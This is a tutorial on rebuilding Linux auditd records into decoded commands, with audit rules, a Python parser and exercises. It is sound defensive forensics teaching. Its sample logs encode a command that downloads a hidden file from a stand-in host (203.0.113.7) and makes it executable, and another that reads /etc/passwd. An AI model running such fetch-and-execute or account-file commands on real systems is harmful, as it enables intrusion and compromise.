## Reassembling One auditd Event

### Advance Organizer

**Goal.** You will write an audit rule that records every program start, then rebuild the scattered lines it produces into one decoded command.

**What you already have**

- **How a command becomes a process (ch01.it01):** a parent creates a child with `fork`/`clone`, and `execve` replaces the child's program and passes it an argument list.
- **Read, parse, keep (ch00.it05):** you loop over lines, turn each into a dictionary, and keep what passes a filter.

**When this procedure applies.** You have Linux audit logs and need to answer "what command ran, from which folder, by which process?"

**Terms used here**

| Term | Plain meaning |
| --- | --- |
| Kernel | The core of the operating system, which carries out system calls |
| `auditd` | The background program that writes the kernel's audit records, usually to `/var/log/audit/audit.log` |
| Audit record | One line of that file, tagged with a `type=` |
| Parser | A program that turns raw text into named fields |

In ch00.it01 a log line was a witness statement. Here, one incident is described by **several statements**, each covering a different detail. You must collect all of them before you know what happened.

> [!question] Entry Prediction
>
> 
>
```text
type=SYSCALL msg=audit(1798077000.050:8790): arch=c000003e syscall=59 pid=2101 key="exec_log"
type=EXECVE msg=audit(1798077000.050:8790): argc=3 a0="ls" a1="-l" a2=2F746D702F6D792066696C6573
type=CWD msg=audit(1798077000.050:8790): cwd="/root"
type=PATH msg=audit(1798077000.050:8790): item=0 name="/usr/bin/ls"
```
>
> How many commands ran? A colleague says `a2` is encrypted. Do you agree?

> [!check]- Answer & Why  
> **One command.** All four lines carry the same stamp, `1798077000.050:8790`, so they describe one event.
>
> **`a2` is not encrypted.** It is the text `/tmp/my files` written in hexadecimal. It was written that way because it contains a space. Anyone can reverse it without a secret key.

### Conceptual Why + Worked Example

**Why one action produces many lines**

The kernel learns different facts while handling one system call: who made it, what arguments were passed, which folder the process was in, and which files were looked up. Each kind of fact gets its own record type.

| Record type | What it contributes |
| --- | --- |
| `SYSCALL` | Which call ran, whether it succeeded, process ID, parent process ID, user ID |
| `EXECVE` | The argument list |
| `CWD` | The current working directory (the folder the process was in) |
| `PATH` | A file name the kernel looked up; often more than one line |

This is a **multi-record event sharing a serial number**. In `msg=audit(1798077600.412:8812)`, the first number is the time (seconds since 1 January 1970 UTC), and `8812` is the serial number.

```mermaid
flowchart TD
  R["Audit rule: record execve"] --> K["Kernel matches one system call"]
  K --> N["One event with one time and serial stamp"]
  N --> S["SYSCALL line"]
  N --> E["EXECVE line"]
  N --> C["CWD line"]
  N --> P["PATH lines"]
  S --> G["Parser groups by host, time, serial"]
  E --> G
  C --> G
  P --> G
  G --> J["One decoded command"]
```

**Step 1: Write the rule that selects system calls**

An **audit rule selecting system calls** tells the kernel which calls to record. Run these as root:

```bash
auditctl -a always,exit -F arch=b64 -S execve -S execveat -k exec_log
auditctl -a always,exit -F arch=b32 -S execve -S execveat -k exec_log
auditctl -l    # list loaded rules to confirm
```

| Part | Meaning | Why it is there |
| --- | --- | --- |
| `-a always,exit` | Record when a matching call finishes | By then, success or failure is known |
| `-F arch=b64` / `b32` | Match 64-bit or 32-bit calls | The two have different call numbers, so each needs a rule |
| `-S execve -S execveat` | The calls to record | Both start programs; watching only one leaves a way around |
| `-k exec_log` | Attach a searchable label | Lets you find this rule's events later |

To keep the rules after a reboot, put each line, without the word `auditctl`, in `/etc/audit/rules.d/30-exec.rules` and run `augenrules --load`.

**Step 2: Read the raw lines**

These records are trimmed to the fields this unit uses. Two events are interleaved, and both have the same time.

```text
type=SYSCALL msg=audit(1798077600.412:8812): arch=c000003e syscall=59 success=yes a0=55d1c3a9 items=2 ppid=2140 pid=2177 uid=33 key="exec_log"
type=EXECVE msg=audit(1798077600.412:8812): argc=3 a0="sh" a1="-c" a2=6375726C202D7320687474703A2F2F3230332E302E3131332E372F75202D6F202F746D702F2E753B2063686D6F64202B78202F746D702F2E75
type=SYSCALL msg=audit(1798077600.412:8813): arch=c000003e syscall=59 success=yes a0=7ffc02b1 items=2 ppid=901 pid=2178 uid=1001 key="exec_log"
type=CWD msg=audit(1798077600.412:8812): cwd="/var/www/app"
type=EXECVE msg=audit(1798077600.412:8813): argc=2 a0="date" a1="+%s"
type=PATH msg=audit(1798077600.412:8812): item=0 name="/bin/sh"
type=CWD msg=audit(1798077600.412:8813): cwd="/home/ana"
type=PATH msg=audit(1798077600.412:8812): item=1 name="/lib64/ld-linux-x86-64.so.2"
type=PATH msg=audit(1798077600.412:8813): item=0 name="/usr/bin/date"
type=PATH msg=audit(1798077600.412:8813): item=1 name="/lib64/ld-linux-x86-64.so.2"
```

- **Ten lines are two events.** Counting lines would overstate activity five times.
- **Time alone cannot separate them.** The serial number does.
- **`a0` means two different things.** In `SYSCALL`, it is a raw value handed to the kernel, typically a memory address. In `EXECVE`, it is the first argument. Merging all lines into one flat dictionary would overwrite one with the other.
- The `ld-linux` line is a helper file that Linux loads to start many programs. It is not a second command.

**Step 3: Decode the hex**

A **hex-encoded field** writes each byte (for plain English text, one character) as two hexadecimal digits. Hexadecimal counts in sixteens using `0`–`9`, then `A`–`F` for 10–15. So `6C` is $6 \times 16 + 12 = 108$, the code for `l`.

| Hex | `63` | `75` | `72` | `6C` | `20` | `2D` | `73` |
| --- | --- | --- | --- | --- | --- | --- | --- |
| Character | `c` | `u` | `r` | `l` | space | `-` | `s` |

Decoding all of `a2` gives:

```text
curl -s http://203.0.113.7/u -o /tmp/.u; chmod +x /tmp/.u
```

The shell was told to download a file into `/tmp` and then make it runnable.

**Why hex exists:** a space, quote mark, or line break inside a value could break the `name=value` layout, or even imitate a fake log line. The kernel writes such text as hex. It does the same for non-English characters.

**The decoding rule for text fields:** quoted means literal; unquoted means hex. Judge by the quotes, never by how the value looks. Numbers such as `argc=3` or `pid=2177` are not text fields, so leave them alone.

**Step 4: Parse, group, rebuild**

```python
import json
import re
from datetime import datetime, timezone

STAMP = re.compile(r"msg=audit\((\d+\.\d+):(\d+)\):")   # finds time and serial
FIELD = re.compile(r'(\S+?)=("[^"]*"|\S+)')             # finds name=value

# (arch, syscall number) pairs that mean "start a program"
START_CALLS = {("c000003e", "59"), ("c000003e", "322"),   # 64-bit
               ("40000003", "11"), ("40000003", "358")}   # 32-bit

def text(raw):
    """Decode a TEXT field: quoted is literal, unquoted is hex."""
    if raw.startswith('"'):
        return raw[1:-1]                 # why: just remove the quotes
    if raw == "(null)":
        return None                      # why: means "no value"
    return bytes.fromhex(raw).decode("utf-8", errors="backslashreplace")

events = {}                              # stamp -> {record type -> [records]}
with open("audit.log", errors="replace") as log:
    for line in log:
        line = line.split("\x1d")[0]     # drop optional extra translations
        stamp = STAMP.search(line)
        if stamp is None:
            continue
        fields = dict(FIELD.findall(line))
        key = (fields.get("node"), stamp.group(1), stamp.group(2))  # node = host name
        records = events.setdefault(key, {})
        records.setdefault(fields["type"], []).append(fields)  # why: keep types apart

def rebuild(key, records):
    if "SYSCALL" not in records:
        return None
    call = records["SYSCALL"][0]
    if (call["arch"], call["syscall"]) not in START_CALLS:
        return None

    execve = {}
    for record in records.get("EXECVE", []):
        execve.update(record)            # safe: all the same record type

    args, all_args = [], True
    for i in range(int(execve.get("argc", "0"))):
        name = f"a{i}"
        if name in execve:
            args.append(text(execve[name]))
        else:                            # very long argument split into pieces
            args.append(None)
            all_args = False

    paths = sorted(records.get("PATH", []), key=lambda p: int(p["item"]))
    cwd = text(records["CWD"][0]["cwd"]) if "CWD" in records else None
    has_args = "EXECVE" in records or call["success"] == "no"
    node, seconds, serial = key
    when = datetime.fromtimestamp(float(seconds), timezone.utc)

    return {
        "host": node, "utc": when.isoformat(timespec="milliseconds"),
        "serial": int(serial), "pid": int(call["pid"]),
        "ppid": int(call["ppid"]), "uid": int(call["uid"]),
        "success": call["success"], "args": args, "cwd": cwd,
        "paths": [text(p["name"]) for p in paths],
        # why: items says how many PATH lines to expect
        "complete": (has_args and all_args and cwd is not None
                     and len(paths) == int(call["items"])),
    }

for key, records in events.items():
    event = rebuild(key, records)
    if event:
        print(json.dumps(event))
```

**Output** for event 8812 (wrapped here for reading):

```json
{"host": null, "utc": "2026-12-24T02:00:00.412+00:00", "serial": 8812,
 "pid": 2177, "ppid": 2140, "uid": 33, "success": "yes",
 "args": ["sh", "-c", "curl -s http://203.0.113.7/u -o /tmp/.u; chmod +x /tmp/.u"],
 "cwd": "/var/www/app",
 "paths": ["/bin/sh", "/lib64/ld-linux-x86-64.so.2"], "complete": true}
```

**Why keep `args` as a list:** joining them with spaces would lose where one argument ends and the next begins. To check your work by hand, `ausearch -k exec_log -i` shows these events grouped and decoded.

The `curl` and `chmod` programs that this shell starts will each appear as **separate events** with their own serial numbers.

### Faded Example

Two hosts send their logs to one file. `CWD` and `PATH` lines are left out of this excerpt.

```text
node=web02 type=SYSCALL msg=audit(1798079400.007:512): arch=c000003e syscall=59 success=yes items=2 ppid=3301 pid=3355 uid=33 key="exec_log"
node=db01 type=SYSCALL msg=audit(1798079400.007:512): arch=c000003e syscall=59 success=yes items=2 ppid=870 pid=3355 uid=999 key="exec_log"
node=web02 type=EXECVE msg=audit(1798079400.007:512): argc=3 a0="sh" a1="-c" a2=636174202F6574632F706173737764
node=db01 type=EXECVE msg=audit(1798079400.007:512): argc=2 a0="psql" a1="--version"
```

> [!question] Fill the blanks  
> **A.** `auditctl -a always,exit -F arch=b64 -S ______ -S ______ -k exec_log`
>
> **B.** `key = (______, stamp.group(1), stamp.group(2))`
>
> **C.**
>
> 
>
```python
if raw.startswith(______):
    return raw[1:-1]
return ______.decode("utf-8", errors="backslashreplace")
```
>
> **D.** How many events are shown? Decode `web02`'s `a2`. What value will `complete` have?
>
> Codes you need: `20` space, `2F` `/`, `61` `a`, `63` `c`, `64` `d`, `65` `e`, `70` `p`, `73` `s`, `74` `t`, `77` `w`.

> [!check]- Answer & Why  
> **A.** `execve` and `execveat`. Both start programs.
>
> **B.** `fields.get("node")`. Each host counts its own serial numbers, so two hosts can collide. Here even the time and process ID match, which is unlikely but possible.
>
> **C.** `'"'` and `bytes.fromhex(raw)`. The quote mark is the signal that separates literal text from hex.
>
> **D.** **Two events.** `a2` is `cat /etc/passwd`, a command that reads the system's list of user accounts. `complete` is **false** for both, because the excerpt has no `CWD` or `PATH` lines. The flag means "do not treat this as the whole picture". It does not mean the command did not run.

### Boundary Conditions & Failure Modes

| Situation | What goes wrong | What to do |
| --- | --- | --- |
| Event split across `audit.log` and a rotated (older, renamed) file | Each half looks incomplete | Load the files into the same `events` dictionary, oldest first |
| Live stream with no final line | You may emit an event before all its lines arrive | Hold each stamp for a short wait, such as 2 seconds, then emit it and remove it from memory |
| Very long argument | It appears as `a1_len`, `a1[0]`, `a1[1]`, possibly across several `EXECVE` lines | Join the hex pieces in order, then decode once; this parser only flags it |
| Failed start (`success=no`) | There is usually no `EXECVE` line | Keep the event; an attempt is still evidence |
| Another processor type, such as ARM64 | `arch` and call numbers differ | Add the correct pairs to `START_CALLS` |
| Commands built into the shell, such as `cd` or `echo` | No new program starts, so this rule records nothing | Do not read silence as "nothing happened" |
| Secrets typed as arguments | Passwords end up in the log, and hex does not hide them | Restrict who can read the logs |

Other record types, such as `PROCTITLE`, may share the stamp. This parser stores them but does not use them.

**Recording is not detecting**

A `key` is a label on an event, not a verdict that it is malicious. Volume grows quickly. In a **hypothetical** case, 50,000 program starts a day at 6 lines each produce 300,000 lines.

Suppose you then alert on every `sh -c`, which matches 1,500 events, and only 2 of those are the attacker's. Precision is $2/1500 \approx 0.13\%$.

Collecting more lines does not improve that number. Rebuilding events into consistent named fields lets you write narrower conditions and compare each host with what is normal for it.

### Exit Check (Unassisted Problem & Transfer)

> [!question] Unassisted Problem
>
> 1. From memory, write the rule or rules that record both program-start calls for 64-bit and 32-bit programs, labelled `proc_start`.
> 2. Rebuild the events below. For each, give the event count it belongs to, its arguments, its folder, whether it succeeded, and whether it is complete.
>
> 
>
```text
type=SYSCALL msg=audit(1798081200.900:9001): arch=c000003e syscall=59 success=yes items=2 ppid=4100 pid=4188 uid=1001 key="proc_start"
type=SYSCALL msg=audit(1798081200.900:9002): arch=c000003e syscall=59 success=no items=1 ppid=4100 pid=4189 uid=1001 key="proc_start"
type=EXECVE msg=audit(1798081200.900:9001): argc=3 a0="grep" a1="deadbeef" a2="notes.txt"
type=CWD msg=audit(1798081200.900:9002): cwd=2F686F6D652F616E612F6F6C642066696C6573
type=CWD msg=audit(1798081200.900:9001): cwd="/home/ana"
type=PATH msg=audit(1798081200.900:9002): item=0 name="/usr/local/bin/backup"
type=PATH msg=audit(1798081200.900:9001): item=0 name="/usr/bin/grep"
type=PATH msg=audit(1798081200.900:9001): item=1 name="/lib64/ld-linux-x86-64.so.2"
```
>
> Codes you need: `20` space, `2F` `/`, `61` `a`, `64` `d`, `65` `e`, `66` `f`, `68` `h`, `69` `i`, `6C` `l`, `6D` `m`, `6E` `n`, `6F` `o`, `73` `s`.

> [!check]- Answer & Why  
> **Rules**
>
> 
>
```bash
auditctl -a always,exit -F arch=b64 -S execve -S execveat -k proc_start
auditctl -a always,exit -F arch=b32 -S execve -S execveat -k proc_start
```
>
> **Events: two**
>
| Serial | Arguments | Folder | Success | Complete |
| --- | --- | --- | --- | --- |
| 9001 | `grep`, `deadbeef`, `notes.txt` | `/home/ana` | yes | true |
| 9002 | none recorded | `/home/ana/old files` | no | true |
>
> **Why**
>
> - `deadbeef` is quoted, so it is literal text, even though it looks like hex.
> - The folder in 9002 is unquoted, so it is hex. The space forced that encoding.
> - A failed start normally lacks `EXECVE`. It still shows that process 4189 tried to start `/usr/local/bin/backup`.
> - Each event has as many `PATH` lines as its `items` value says.

> [!question] Transfer: a different system call  
> You add `auditctl -a always,exit -F arch=b64 -S connect -k net_connect`, which records attempts to open a connection. One event contains:
>
> 
>
```text
type=SYSCALL msg=audit(1798081260.114:9050): arch=c000003e syscall=42 pid=4200 uid=33 key="net_connect"
type=SOCKADDR msg=audit(1798081260.114:9050): saddr=02000050CB0071070000000000000000
```
>
> Which parts of your method still work? Would decoding `saddr` with `text()` help?

> [!check]- Answer & Why  
> **Still works:** grouping by host, time, and serial, keeping record types separate, and filtering on `arch` and `syscall` (with the new number).
>
> **`text()` would not help.** `saddr` is hex, but it holds packed numbers rather than characters. You must read it by position.
>
| Hex | Meaning | Value |
| --- | --- | --- |
| `0200` | Address family (stored low byte first on this processor) | 2, meaning IPv4 |
| `0050` | Port | $5 \times 16 = 80$ |
| `CB 00 71 07` | IP address, one number per byte | `203.0.113.7` |
| remaining zeros | Padding | none |
>
> Process 4200 tried to connect to port 80 at `203.0.113.7`, the address seen in the worked example. That shared address is a lead to follow. These two lines alone do not prove the two events belong to the same activity. Hex describes **how bytes are written**, not what they mean, and it is still not encryption.

### Retention Anchors

**Decision triggers**

- When you see audit lines, group them before counting or filtering commands.
- When a text value is unquoted, decode it from hex.
- When `complete` is false, look for the missing lines before drawing conclusions.

**Invariants**

- One event has one stamp: time plus serial number. Across hosts, add the host name.
- A field name has meaning only within its record type.
- Quoted means literal; unquoted text means hex.

**Common error traps**

| Trap | Correction |
| --- | --- |
| "One line is one event" | One event is often several lines |
| "The hex is encrypted" | It is an encoding that anyone can reverse |
| Merging all records into one dictionary | `SYSCALL a0` and `EXECVE a0` collide |
| Writing only the `b64` rule | 32-bit calls go unrecorded |
| Treating a key match as an attack | The key only says which rule matched |

**Next Steps:** you can now recover what was run. The next unit, **Who Really Did It**, asks which account was behind it.
